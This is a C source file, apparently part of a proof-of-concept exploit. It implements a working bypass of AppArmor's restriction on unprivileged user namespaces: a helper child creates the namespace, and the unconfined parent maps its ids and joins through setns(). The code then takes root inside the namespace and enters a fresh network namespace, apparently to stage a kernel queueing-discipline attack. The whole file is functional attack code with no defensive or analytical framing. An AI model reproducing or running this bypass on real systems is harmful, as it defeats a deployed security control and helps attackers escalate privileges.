#include "poc.h"

/*
 * AppArmor userns bypass: the child creates the user namespace and is
 * transitioned to the restricted unprivileged_userns profile.  The parent
 * stays unconfined, writes the child's uid/gid maps, and enters through
 * setns(), which does not invoke userns_create again.
 */

void private_namespaces(void)
{
	uid_t uid = getuid();
	gid_t gid = getgid();
	char map[80], path[64], ch;
	int syncfd[2], nsfd;
	pid_t pid;

	log_step("entering user namespace (outer uid=%u gid=%u)",
		 (unsigned)uid, (unsigned)gid);
	/* Sync pipe reports when the child has created its userns. */
	if (pipe2(syncfd, O_CLOEXEC))
		fatal("namespace setup failed");
	pid = fork();
	if (pid < 0)
		fatal("namespace setup failed");
	if (pid == 0) {
		/* Child creates the userns, reports it, then waits to be mapped. */
		close(syncfd[0]);
		if (unshare(CLONE_NEWUSER))
			_exit(100);
		if (write(syncfd[1], "R", 1) != 1)
			_exit(101);
		close(syncfd[1]);
		for (;;)
			pause();
	}
	/* Parent waits for the child's unshare before writing its maps. */
	close(syncfd[1]);
	if (read(syncfd[0], &ch, 1) != 1)
		fatal("namespace setup failed");
	close(syncfd[0]);

	/* Deny setgroups, then map namespace uid/gid 0 to the outer ids. */
	snprintf(path, sizeof(path), "/proc/%d/setgroups", (int)pid);
	write_proc(path, "deny\n", true);
	snprintf(map, sizeof(map), "0 %lu 1\n", (unsigned long)uid);
	snprintf(path, sizeof(path), "/proc/%d/uid_map", (int)pid);
	write_proc(path, map, false);
	snprintf(map, sizeof(map), "0 %lu 1\n", (unsigned long)gid);
	snprintf(path, sizeof(path), "/proc/%d/gid_map", (int)pid);
	write_proc(path, map, false);
	/* Pin the new userns via nsfs and reap the helper child. */
	snprintf(path, sizeof(path), "/proc/%d/ns/user", (int)pid);
	nsfd = open(path, O_RDONLY | O_CLOEXEC);
	if (nsfd < 0)
		fatal("namespace setup failed");
	kill(pid, SIGKILL);
	waitpid(pid, NULL, 0);
	/* Join via nsfs so the unconfined AppArmor label is preserved. */
	if (setns(nsfd, CLONE_NEWUSER))
		fatal("namespace setup failed");
	close(nsfd);
	/* Become uid/gid 0 inside the new userns. */
	if (setresgid(0, 0, 0) || setresuid(0, 0, 0))
		fatal("namespace setup failed");
	log_ok("user namespace ready (uid=%d gid=%d)", getuid(), getgid());
	/* Fresh netns for the private qdisc topology. */
	log_step("entering network namespace");
	if (unshare(CLONE_NEWNET))
		fatal("namespace setup failed");
}
